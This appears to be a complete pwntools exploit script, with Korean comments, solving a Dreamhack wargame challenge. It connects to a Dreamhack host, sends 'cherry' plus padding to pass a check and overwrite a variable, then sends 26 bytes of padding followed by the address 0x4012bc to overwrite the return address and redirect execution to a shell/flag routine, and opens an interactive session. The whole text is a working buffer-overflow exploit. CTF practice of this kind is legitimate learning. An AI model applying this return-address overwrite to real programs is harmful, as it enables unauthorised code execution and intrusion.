from pwn import *

# 드림핵 서버 연결
p = remote('host3.dreamhack.games', 22679)

# flag 주소 설정
shell = 0x4012bc

# 첫 번째 입력: 조건 통과 + 변수 영역 덮기
p.recvuntil(b': ')
p.send(b'cherry' + b'A'*10)

# 두 번째 입력: RET까지 거리(26) 채우고 flag 주소 넣기
p.recvuntil(b': ')
payload = b'A'*26 + p64(shell)
p.send(payload)

# 실행
p.interactive()
